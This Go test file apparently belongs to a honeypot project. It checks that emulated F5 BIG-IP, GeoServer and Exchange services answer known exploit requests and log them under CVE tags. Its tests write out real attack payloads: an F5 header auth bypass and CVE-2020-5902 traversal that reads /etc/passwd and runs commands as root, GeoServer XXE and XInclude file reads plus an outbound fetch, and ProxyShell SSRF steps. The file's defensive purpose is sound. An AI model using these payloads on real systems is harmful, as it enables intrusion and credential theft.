package web

import (
	"encoding/json"
	"net/url"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
)

// The balancer's API runs commands for whoever knows the trick with the header, or a password; its pages for itself do
// for anybody.
func TestF5(t *testing.T) {
	b := with(t, "f5")
	const at, super = "/mgmt/tm/util/bash", `"commandResult":"uid=0(root)`
	b.check(b.get("/tmui/login.jsp"), 200, "BIG-IP&reg;- "+b.d.Machine.Hostname+"<") // the name its shell has
	run := `{"command":"run","utilCmdArgs":"-c 'id;pwd'"}`
	b.check(b.do("POST", at, run), 401, `"kind":":resterrorresponse"`)
	b.check(b.do("POST", at, run, append(basicAuth("admin", ""), "X-F5-Auth-Token", "a", "Connection", "keep-alive, X-F5-Auth-Token")...), 200, super, `\n/\n"`)
	b.check(b.do("POST", at, run, append(basicAuth("admin", ""), "X-F5-Auth-Token", "a")...), 401)
	b.check(b.do("POST", at, run, "X-F5-Auth-Token", "ABCDEFGHIJKLMNOPQRSTUVWXYZ"), 401)

	r := b.check(b.do("POST", "/mgmt/shared/authn/login", `{"username":"admin","password":"pass-1"}`), 200, `"token":{"token":"`)
	var in struct{ Token struct{ Token string } }
	if err := json.Unmarshal([]byte(r.body), &in); err != nil || len(in.Token.Token) != 26 {
		t.Fatal(err, in)
	}
	b.check(b.do("POST", at, run, "X-F5-Auth-Token", in.Token.Token), 200, super)

	const page = "/tmui/login.jsp/..;/tmui/locallb/workspace/"
	b.check(b.get(page+"fileRead.jsp?fileName=/etc/passwd"), 200, `{"output":"root:x:0:0:`)
	b.check(b.get(page+"fileRead.jsp?fileName=/etc/f5-release"), 200, "BIG-IP release 1")
	b.check(b.get(page+"tmshCmd.jsp?command=list+auth+user+admin"), 200, "encrypted-password $6$")
	b.check(b.get(page+"tmshCmd.jsp?command=list+/tmp/zq"), 200, "Syntax Error")
	b.check(b.get(page+"tmshCmd.jsp?command=create+cli+alias+private+list+command+bash"), 200, `{"error":"","output":""}`)
	b.check(b.do("POST", page+"fileSave.jsp", "fileName=/tmp/zq&content="+url.QueryEscape("echo $((40+2)); id")), 200)
	r = b.check(b.get(page+"tmshCmd.jsp?command=list+/tmp/zq"), 200, `"output":"42\nuid=0(root)`)
	if !r.tagged("CVE-2020-5902") {
		t.Error("the hole has no number in the log")
	}
}

// A document may name a file, and a query that is kept may include one, for who writes the service's name so that
// nobody asks for a password.
func TestGeoServerFiles(t *testing.T) {
	b := with(t, "geoserver")
	const at = "/geoserver/wfs"
	sld := func(file string) string {
		return `<?xml version="1.0"?><!DOCTYPE x [ <!ENTITY y SYSTEM "` + file + `"> ]><StyledLayerDescriptor version="1.0.0"><NamedLayer><Name>&y;</Name></NamedLayer></StyledLayerDescriptor>`
	}
	ask := at + "?service=WMS&request=GetMap"
	b.check(b.do("POST", ask, sld("/no/such")), 200, "ServiceException", "java.io.FileNotFoundException: /no/such")
	b.check(b.do("POST", ask, sld("file:///etc/passwd")), 200, "Unknown layer: root:x:0:0:")
	b.check(b.do("POST", ask, sld("file:///etc/shadow")), 200, "/etc/shadow (Permission denied)")
	b.check(b.do("POST", ask, sld("file:///etc/")), 200, "\npasswd\n")
	if r := b.do("POST", ask, sld("http://192.0.2.7/x")); len(r.of(event.Forward)) != 1 {
		t.Errorf("the address is not recorded: %+v", r.log)
	}
	keep := func(service string) *reply {
		return b.do("POST", at, `<wfs:CreateStoredQuery xmlns:wfs="http://www.opengis.net/wfs/2.0" service="`+service+`" version="2.0.0"><wfs:StoredQueryDefinition id="zq1"><wfs:QueryExpressionText returnFeatureTypes=""><wfs:Query typeNames="">&lt;xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd" parse="text"/&gt;</wfs:Query></wfs:QueryExpressionText></wfs:StoredQueryDefinition></wfs:CreateStoredQuery>`, "Content-Type", "application/xml")
	}
	describe := at + "?service=WFS&version=2.0.0&request=DescribeStoredQueries&storedQuery_id=zq1"
	b.check(keep("WFS"), 401)
	b.check(b.get(describe), 400)
	if r := b.check(keep("x/WFS"), 200, "CreateStoredQueryResponse", `status="OK"`); !r.tagged("CVE-2026-129243") {
		t.Error("the hole has no number in the log")
	}
	b.check(b.get(describe), 200, "DescribeStoredQueriesResponse", `id="zq1"`, "root:x:0:0:")
	b.check(b.get(at+"?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id=zq1"), 200, "DropStoredQueryResponse")
	if r := b.get(describe); strings.Contains(r.body, "root:") {
		t.Error("it is still there")
	}
}

// ProxyShell goes from a name to its number and leaves its web shell among the drafts, where it is kept for us.
func TestProxyShell(t *testing.T) {
	b := with(t, "owa")
	m := b.d.Machine
	at := func(p string) string {
		return "/autodiscover/autodiscover.json?@example.com" + p + "&Email=autodiscover/autodiscover.json%3F@example.com"
	}
	b.check(b.get(at("/mapi/nspi/?")), 200, "Exchange MAPI/HTTP Connectivity Endpoint")
	ask := func(who string) string {
		return "<Autodiscover><Request><EMailAddress>" + who + "</EMailAddress></Request></Autodiscover>"
	}
	b.check(b.do("POST", at("/autodiscover/autodiscover.xml?"), ask("administrator@example.com")), 200, "can't be found")
	r := b.check(b.do("POST", at("/autodiscover/autodiscover.xml?"), ask("administrator@"+m.WinDNSDomain)), 200, "<LegacyDN>/o=")
	_, dn, _ := strings.Cut(r.body, "<LegacyDN>")
	dn, _, _ = strings.Cut(dn, "</LegacyDN>")
	b.check(b.do("POST", at("/mapi/emsmdb?"), dn+"\x00\x00\x00\x00\x00\xe4\x04"), 200, "with SID S-1-5-21-", "-500 and MasterAccountSid")
	r = b.check(b.do("POST", at("/EWS/exchange.asmx?"), "<t:FileAttachment><t:Name>a.txt</t:Name><t:Content>aGVsbG8=</t:Content></t:FileAttachment>"), 200, "NoError")
	if f := r.of(event.FileUpload); len(f) != 1 || f[0].File != "a.txt" || f[0].Size != 5 || !r.tagged("CVE-2021-34523") {
		t.Errorf("kept %+v", f)
	}
	b.check(b.do("POST", at("/powershell/?X-Rps-CAT=x"), "<s:Envelope/>"), 500, "AccessDenied")
}
